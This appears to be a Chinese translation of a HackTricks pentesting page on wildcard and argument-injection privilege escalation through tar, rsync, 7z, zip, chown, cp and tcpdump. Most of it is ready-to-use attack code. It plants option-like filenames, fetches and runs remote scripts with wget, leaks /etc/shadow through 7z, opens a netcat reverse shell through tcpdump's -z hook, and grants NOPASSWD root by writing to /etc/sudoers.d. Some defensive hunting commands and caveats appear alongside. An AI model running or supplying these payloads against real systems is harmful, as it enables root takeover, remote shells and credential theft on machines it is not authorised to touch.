# <span class="translation-source-anchor" id="wildcards-spare-tricks"></span>通配符妙招

{{#include ../../banners/hacktricks-training.md}}

> 通配符（又称 *glob*）**参数注入**会在特权脚本运行 Unix 二进制程序时发生，例如 `tar`、`chown`、`rsync`、`zip`、`7z` 等，并使用未加引号的通配符（如 `*`）。  
> 由于 shell 会在执行二进制程序**之前**展开通配符， 能够在工作目录中创建文件的攻击者可以构造以 `-` 开头的文件名，使其被解释为**选项而非数据**， 从而悄悄注入任意标志，甚至命令。<sup>[[6]](#references)</sup>
> 本页汇集了实用的利用原语和截至 2026 年的最新研究。

有关特权任务的发现，请参阅[cron 和 systemd 定时器](../processes-crontab-systemd-dbus/cron-and-systemd-timers.md)。有关特定于守护进程的 rsync 暴露情况，请参阅[rsync 渗透测试](../../network-services-pentesting/873-pentesting-rsync.md)。

## <span class="translation-source-anchor" id="chown--chmod"></span>更改所有者 / 更改权限

利用通配符展开时看起来像选项的文件名，滥用 `--reference` 标志，即可**从参考文件复制所有者/组或权限位**。<sup>[[6]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
# attacker-controlled directory
touch -- .drf.php
chmod 777 -- .drf.php
touch -- "--reference=.drf.php"   # ← filename becomes an argument
```

稍后 root 执行类似以下的命令时：

```bash
chown -R alice:alice *.php
chmod -R 644 *.php
```

展开后的 `--reference=.drf.php` 会覆盖显式指定的所有者/模式，使匹配的文件继承 `.drf.php` 的元数据（在上述设置下，这会让攻击者能够写入这些文件）。<sup>[[6]](#references)</sup>

检查整个特权辅助程序，而不只是其中的 `chown` 行。更改所有权可能会清除 set-user-ID 或 set-group-ID 位；[POSIX 将特权场景留给实现自行定义](https://pubs.opengroup.org/onlinepubs/9699919799.2013edition/functions/chown.html)。同一任务中后续的 `chmod` 可能会为之前选中的文件恢复这些位，从而改变结果。在将其视为可执行的提权路径之前，请确认实际命令顺序、可写的 glob 目录、受影响文件及链接的处理方式、最终所有者和模式，以及挂载是否保留 set-user-ID。若辅助程序不可读取，这些步骤就无法确定。

*概念验证与工具*：[`wildpwn`](https://github.com/localh0t/wildpwn)（组合攻击）。<sup>[[7]](#references)</sup>
另请参阅 DefenseCode 的经典论文，了解详情。<sup>[[6]](#references)</sup>

---

## <span class="translation-source-anchor" id="gnu-cp-in-a-privileged-script"></span>特权脚本中的 GNU `cp`

检查以 root 身份运行的脚本：如果它从调用者选定的工作目录中使用裸 glob 进行复制（例如 `cp .version * /etc/app/staged/`），且低权限用户能在该目录中创建文件，就应仔细审查。GNU `cp` 可能会把从 `*` 展开的、以连字符开头的文件名解析为选项。它的 `--preserve=mode` 选项可以在新副本上保留源文件的模式位，而 `--target-directory` 则可以更改复制目标。这两种影响都需要核实具体的脚本分支、目标状态、有效权限、文件系统策略以及 GNU `cp` 的行为；仅凭 sudo 规则或脚本文本本身，无法证明存在提权。为操作数添加 `./` 前缀，或使用 `--` 终止选项解析，可避免 GNU `cp` 将以连字符开头的名称解析为选项（[GNU Coreutils 常见问题解答](https://www.gnu.org/software/coreutils/faq/coreutils-faq.html)， [`cp` 手册](https://www.gnu.org/software/coreutils/manual/html_node/cp-invocation.html)）。

---

## tar

### GNU tar

滥用 GNU tar 的**检查点**功能及检查点操作，即可执行任意命令。<sup>[[10]](#references)</sup>

```bash
# attacker-controlled directory
echo 'echo pwned > /tmp/pwn' > shell.sh
chmod +x shell.sh
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh shell.sh"
```

一旦 root 运行例如 `tar -czf /root/backup.tgz *` 这样的命令，`shell.sh` 就会以 root 身份执行。<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="bsdtar--macos-compressor-override-caveat"></span>bsdtar / macOS 压缩器覆盖注意事项

近期 macOS 上的默认 `tar`（基于 `libarchive`）*不*提供 GNU tar 的 `--checkpoint` 接口，但 bsdtar 文档说明可以使用 **--use-compress-program** 来选择外部压缩器。<sup>[[11]](#references)</sup>

```bash
# macOS example
touch -- "--use-compress-program=sh"
```
当特权脚本运行 `tar -cf backup.tar *` 时，它会通过受害者的 `PATH` 选中 `sh`，而 bsdtar 会将其作为压缩器启动。<sup>[[11]](#references)</sup>这证明了选项注入，但单凭这一点并不能构成 可靠的任意命令执行原语：通配符生成的文件名不能包含 `/`，而且 bsdtar 提供的是归档数据，而非攻击者指定的 shell 命令。要实现代码执行，还需要一个可控的可执行文件，该文件通过 `PATH` 解析，或者需要另一种能够指定有用程序的参数途径。

---

## rsync

`rsync` 可通过 `-e` 和 `--rsync-path` 等命令行标志覆盖远程 shell 或远程二进制文件。<sup>[[12]](#references)</sup>

```bash
# attacker-controlled directory
touch -- "-e sh shell.sh"        # -e <cmd> => use <cmd> instead of ssh
```

如果 root 随后使用 `rsync -az * backup:/srv/` 归档该目录，注入的标志就能通过远程 shell 机制运行 shell。<sup>[[7]](#references)[[12]](#references)</sup>

*PoC*：[`wildpwn`](https://github.com/localh0t/wildpwn)（`rsync` 模式）。

---

## 7-Zip / 7z / 7za

即使特权脚本*采取防御措施*，在通配符前加上 `--`（以停止选项解析），7-Zip 命令行界面仍支持通过在文件名前加 `@` 来指定**文件列表文件**。将这一点与符号链接结合起来，就能*窃取任意文件*。<sup>[[13]](#references)</sup>

```bash
# directory writable by low-priv user
cd /path/controlled
ln -s /etc/shadow   root.txt      # file we want to read
touch @root.txt                  # tells 7z to use root.txt as file list
```

如果 root 执行类似下面的命令：

```bash
7za a /backup/`date +%F`.7z -t7z -snl -- *
```

7-Zip 会尝试将 `root.txt`（→ `/etc/shadow`）作为文件列表读取，随后退出，**并将内容打印到 stderr**。<sup>[[13]](#references)</sup>

这种方式在使用 `-- *` 时依然有效，因为 7-Zip 命令行界面明确接受普通文件名和 `@listfiles` 作为位置参数输入，因此像 `@root.txt` 这样的字面文件名仍会被特殊处理。<sup>[[13]](#references)</sup>

---

## zip

### <span class="translation-source-anchor" id="archive-name-injection-in-info-zip-zip--t"></span>Info-ZIP `zip -T` 中的归档文件名注入

当特权包装程序使用 `zip -T` **测试攻击者命名的归档文件** 时，还存在另一个注入点；即使包装程序将该名称作为一个带引号的参数传递，且从未展开 `*`，也无法避免。受影响的 Unix 版 Info-ZIP 会将归档文件路径名插入用于调用测试器的命令中。归档文件**文件名**中的 shell 元字符（而非归档条目，也不是注入的 `-TT` 选项）随后可能以包装程序的身份执行。<sup>[[19]](#references)[[20]](#references)</sup>

请检查已安装软件包的补丁状态：Debian 已在 `zip` 3.0-16 中修复此问题，供应商的回移补丁可能对应不同版本。原始报告指出，macOS 的 `zip` 版本不受影响。<sup>[[19]](#references)[[21]](#references)</sup>

在受影响版本的临时测试目录中，此无害探测会创建一个文件名中包含 shell 语法的归档文件，然后要求 `zip -T` 对其进行测试。标记文件表明测试器命令已由 shell 解释执行；这**并不**要求控制归档文件的内容，只需创建一个有效的归档文件即可。<sup>[[19]](#references)[[20]](#references)</sup>

```bash
printf 'test\n' > input.txt
zip "';id >marker;'.zip" input.txt
zip -T "';id >marker;'.zip"
cat marker
```

### <span class="translation-source-anchor" id="option-looking-member-filenames"></span>类似选项的成员文件名

当应用程序将用户控制的文件名传递给 `zip`（通过通配符，或在不使用 `--` 的情况下枚举名称）时，还有另外两种实用的基本方法。这些方法要求控制作为 *成员* 传递的参数，而不是归档路径名。<sup>[[2]](#references)[[3]](#references)</sup>

- 通过测试钩子实现 RCE：`-T` 启用“测试归档”，而 `-TT <cmd>` 可将测试器替换为任意程序（长选项形式：`--unzip-command <cmd>`）。如果能够注入以 `-` 开头的文件名，请将标志拆分到不同文件名中，以便短选项解析正常工作。<sup>[[2]](#references)[[3]](#references)</sup>

```bash
# Attacker-controlled filenames (e.g., in an upload directory)
# 1) A file literally named: -T
# 2) A file named: -TT wget 10.10.14.17 -O s.sh; bash s.sh; echo x
# 3) Any benign file to include (e.g., data.pcap)
# When the privileged code runs: zip out.zip <files...>
# zip will execute: wget 10.10.14.17 -O s.sh; bash s.sh; echo x
```

备注
- 不要尝试使用单个文件名，例如 `'-T -TT <cmd>'`——短选项会按字符逐个解析，因此会失败。请像示例那样使用独立的标记。<sup>[[3]](#references)</sup>
- 如果应用会从文件名中剥除斜杠，可以从不带路径的主机名/IP 下载（默认路径为 `/index.html`），再用 `-O` 保存到本地，然后执行。<sup>[[3]](#references)</sup>
- 可以使用 `-sc`（显示处理后的 argv）或 `-h2`（更多帮助）调试解析过程，了解这些标记是如何被处理的。<sup>[[3]](#references)</sup>

示例（zip 3.0 上的本地行为）。<sup>[[3]](#references)</sup>

```bash
zip test.zip -T '-TT wget 10.10.14.17/shell.sh' test.pcap    # fails to parse
zip test.zip -T '-TT wget 10.10.14.17 -O s.sh; bash s.sh' test.pcap  # runs wget + bash
```

- 数据外泄/泄漏：如果 Web 层会回显 `zip` 的 stdout/stderr（简单包装器中很常见），注入的 `--help` 等标志，或错误选项导致的失败信息，就会出现在 HTTP 响应中，从而确认命令行注入并帮助调整载荷。<sup>[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="additional-option-injection-candidates"></span>其他选项注入候选项

当特权包装程序使用通配符展开可写目录时，值得检查这些有文档记录的选项钩子。<sup>[[15]](#references)[[16]](#references)[[17]](#references)</sup>

| 二进制文件 | 可利用的标志 | 效果 |
| --- | --- | --- |
| `flock` | `-c <cmd>` | 将命令字符串传递给 shell |
| `git`   | `-c core.sshCommand=<cmd>` | 在 Git 获取/推送时使用 `<cmd>` 而非 SSH |
| `scp`   | `-S <program>` | 使用备用的 SSH 兼容连接程序 |

除了经典的 *tar/rsync/zip* 之外，这些基础手法也值得检查。

---

## <span class="translation-source-anchor" id="hunting-vulnerable-wrappers-and-jobs"></span>排查易受攻击的包装程序和作业

近期案例研究和检测指南表明，通配符/argv 注入已不再只是 **cron + tar** 的问题。<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup> 同类漏洞仍不断出现在：

- 可从攻击者控制的上传目录中“将所有内容下载为 zip/tar”的 Web 功能
- 暴露了 **tcpdump** 包装程序的供应商/设备调试 shell，其中的文件名/筛选器字段可由攻击者控制
- 在可写目录上调用 `tar`、`rsync`、`7z`、`zip`、`chown` 或 `chmod` 的备份或轮转作业

实用的初步排查命令（`pspy` 调用使用其文档中说明的进程/文件事件及时间间隔标志）。<sup>[[14]](#references)</sup>

```bash
# Hunt for interesting binaries fed with globs or positional user data
rg -n --hidden --follow \
  '(tar|bsdtar|rsync|zip|7z|7za|chown|chmod|tcpdump).*(\*|\$@|\$\*)' \
  /etc /opt /usr/local /srv 2>/dev/null

# Watch real argv during cron/systemd execution
pspy64 -pf -i 1000 | rg 'tar|rsync|zip|7z|tcpdump|chown|chmod'

# Sudoers rules that constrain one argument but still allow extra flags
sudo -l
rg -n 'tcpdump|zip|tar|rsync' /etc/sudoers /etc/sudoers.d 2>/dev/null
```

快速判断要点：

- 对许多 GNU 工具而言，`-- *` 是个不错的修复方法，但对 `7z`/`7za` **无效**，因为 `@listfiles` 会被单独解析。<sup>[[13]](#references)</sup>
- 对于 `zip`，留意那些直接枚举用户可控文件名的包装程序；即使没有 shell 通配符，短选项拆分（`-T` + `-TT <cmd>`）仍然有效。<sup>[[2]](#references)[[3]](#references)</sup>
- 对于 `tcpdump`，特别留意允许你控制**输出文件名**、**轮转设置**或**捕获文件回放**参数的包装程序。<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="tcpdump-rotation-hooks--g-w-z-rce-via-argv-injection-in-wrappers"></span>tcpdump 轮转钩子（-G/-W/-z）：包装程序中的 argv 注入可导致远程代码执行

当受限 shell 或供应商包装程序通过拼接用户可控字段（例如“文件名”参数）来构建 `tcpdump` 命令行，却未进行严格的引号处理或验证时，你就可以偷偷加入额外的 `tcpdump` 标志。组合使用 `-G`（基于时间的轮转）、`-W`（限制文件数量）和 `-z <cmd>`（轮转后执行的命令），即可在运行 tcpdump 的用户权限下执行任意命令（设备上通常是 root）。<sup>[[1]](#references)[[4]](#references)[[18]](#references)</sup>

Preconditions:

- 你可以影响传递给 `tcpdump` 的 `argv`（例如通过类似 `/debug/tcpdump --filter=... --file-name=<HERE>` 的包装程序）。<sup>[[4]](#references)[[18]](#references)</sup>
- 包装程序不会对文件名字段中的空格或以 `-` 开头的标记进行清理。<sup>[[4]](#references)</sup>

经典 PoC（从可写路径执行反向 Shell 脚本）。<sup>[[4]](#references)[[18]](#references)</sup>

```sh
# Reverse shell payload saved on the device (e.g., USB, tmpfs)
cat > /mnt/disk1_1/rce.sh <<'EOF'
#!/bin/sh
rm -f /tmp/f; mknod /tmp/f p; cat /tmp/f|/bin/sh -i 2>&1|nc 192.0.2.10 4444 >/tmp/f
EOF
chmod +x /mnt/disk1_1/rce.sh

# Inject additional tcpdump flags via the unsafe "file name" field
/debug/tcpdump --filter="udp port 1234" \
  --file-name="test -i any -W 1 -G 1 -z /mnt/disk1_1/rce.sh"

# On the attacker host
nc -6 -lvnp 4444 &
# Then send any packet that matches the BPF to force a rotation
printf x | nc -u -6 [victim_ipv6] 1234
```

Details:

- `-G 1` 每秒轮转一次，而 `-W 1` 会在轮转一个文件后停止；轮转前，捕获必须收到一个匹配的数据包。<sup>[[18]](#references)</sup>
- `-z <cmd>` 会在每次轮转后运行一次命令，并将已关闭的保存文件路径作为参数传入；请确保脚本/解释器的参数处理方式与载荷相符。<sup>[[18]](#references)</sup>

无需可移动介质的变体：

- 如果你有其他写入文件的原语（例如，允许重定向输出的独立命令包装器），可将脚本放到已知路径，然后触发 `-z /path/script.sh`；如有需要，让脚本自行调用 `/bin/sh`。<sup>[[18]](#references)</sup>
- 如果供应商提供的包装器允许你选择轮转路径，则只有在同时使用会解析其保存文件参数的轮转后命令时，才审查该路径控制功能；仅控制路径并不会执行文件内容。<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="sudoers-tcpdump-with-wildcardsadditional-args--arbitrary-writeread-and-root"></span>sudoers：tcpdump 配合通配符/额外参数 → 任意读写并获取 root 权限

sudoers 规则反模式示例：<sup>[[3]](#references)</sup>

```text
(ALL : ALL) NOPASSWD: /usr/bin/tcpdump -c10 -w/var/cache/captures/*/<GUID-PATTERN> -F/var/cache/captures/filter.<GUID-PATTERN>
```

根据 tcpdump 文档所述的解析器，该规则仍允许使用多个选项：<sup>[[3]](#references)[[18]](#references)</sup>
- `*` 通配符和宽松模式仅限制第一个 `-w` 参数。`tcpdump` 接受多个 `-w` 选项；最后一个选项生效。<sup>[[3]](#references)[[18]](#references)</sup>
- 该规则未锁定其他选项，因此允许使用 `-Z`、`-r`、`-V` 等选项。<sup>[[3]](#references)[[18]](#references)</sup>

相关原语如下文所述。<sup>[[3]](#references)[[18]](#references)</sup>
- 通过第二个 `-w` 覆盖目标路径（第一个参数仅用于满足 sudoers 规则）。<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ \
  -w /dev/shm/out.pcap \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- 在第一个 `-w` 参数中使用路径遍历，逃出受限目录树。<sup>[[3]](#references)</sup>

```bash
sudo tcpdump -c10 \
  -w/var/cache/captures/a/../../../../dev/shm/out \
  -F/var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- 使用 `-Z root` 强制设置输出文件所有者（可在任意位置创建 root 所有的文件）。<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -w /dev/shm/root-owned \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- 通过重放精心构造的捕获文件，使用 `-r` 执行 PCAP 格式写入。`-w` 输出包含二进制 PCAP 标头，因此它**不是**通用的、可精确写入任意字节的方法。不过，sudoers 这样的文本使用方即使因标头语法无效而拒绝它，仍可能接受后续的载荷行；依赖这种写入方式之前，请先确认该使用方的行为。<sup>[[3]](#references)[[18]](#references)</sup>

<details>
<summary>重放包含 sudoers 行的 PCAP 文件</summary>

```bash
# On attacker box: craft a UDP packet stream that carries the target line
printf '\n\nfritz ALL=(ALL:ALL) NOPASSWD: ALL\n' > sudoers
sudo tcpdump -w sudoers.pcap -c10 -i lo -A udp port 9001 &
cat sudoers | nc -u 127.0.0.1 9001; kill %1

# On victim (sudoers rule allows tcpdump as above)
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -r sudoers.pcap -w /etc/sudoers.d/1111-aaaa \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
# The output begins with PCAP bytes; validate the target parser before using it.
```

</details>

- 使用 `-V <file>` 任意读取文件/泄露机密（解析保存文件列表）。错误诊断信息经常会回显行内容，从而泄露文件内容。<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -V /root/root.txt \
  -w /tmp/dummy \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

---



## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [GTFOBins - tcpdump](https://gtfobins.github.io/gtfobins/tcpdump/)
- [2] [GTFOBins - zip](https://gtfobins.github.io/gtfobins/zip/)
- [3] [0xdf - HTB Dump：Zip 参数注入实现 RCE + tcpdump sudo 配置错误提权](https://0xdf.gitlab.io/2025/11/04/htb-dump.html)
- [4] [FiberGateway GR241AG - 完整漏洞利用链](https://r0ny.net/FiberGateway-GR241AG-Full-Exploit-Chain/)
- [5] [Elastic - 检测到通过通配符注入触发 Shell 的潜在风险](https://www.elastic.co/guide/en/security/current/prebuilt-rule-8-19-20-potential-shell-via-wildcard-injection-detected.html)
- [6] [回到未来：Unix 通配符失控（DefenseCode）](https://www.exploit-db.com/papers/33930)
- [7] [wildpwn](https://github.com/localh0t/wildpwn)
- [8] [GNU Coreutils `chown` 调用](https://www.gnu.org/software/coreutils/manual/html_node/chown-invocation.html)
- [9] [GNU Coreutils `chmod` 调用](https://www.gnu.org/software/coreutils/manual/html_node/chmod-invocation.html)
- [10] [GNU tar 检查点](https://www.gnu.org/software/tar/manual/html_section/checkpoints.html)
- [11] [bsdtar(1) 手册](https://man.freebsd.org/cgi/man.cgi?query=bsdtar&sektion=1)
- [12] [rsync(1) 手册](https://download.samba.org/pub/rsync/rsync.1)
- [13] [7-Zip 命令行语法](https://7-zip.opensource.jp/chm/cmdline/syntax.htm)
- [14] [pspy](https://github.com/DominicBreuker/pspy)
- [15] [flock(1) 手册](https://kernel.googlesource.com/pub/scm/utils/util-linux/util-linux/+/refs/tags/v2.41.1/sys-utils/flock.1.adoc)
- [16] [Git configuration documentation](https://git-scm.com/docs/git-config)
- [17] [OpenBSD `scp` 手册](https://man.openbsd.org/scp)
- [18] [tcpdump(8) 手册](https://man7.org/linux/man-pages/man8/tcpdump.8.html)
- [19] [Harry Sintonen - Info-ZIP 测试选项命令注入](https://sintonen.fi/advisories/infozip-test-option-command-injection.txt)
- [20] [oss-security - Info-ZIP 测试选项命令注入披露](https://www.openwall.com/lists/oss-security/2026/08/14/1)
- [21] [Debian - Info-ZIP 命令注入修复](https://sources.debian.org/data/main/z/zip/3.0-16/debian/patches/fix-command-injection.patch)
{{#include ../../banners/hacktricks-training.md}}
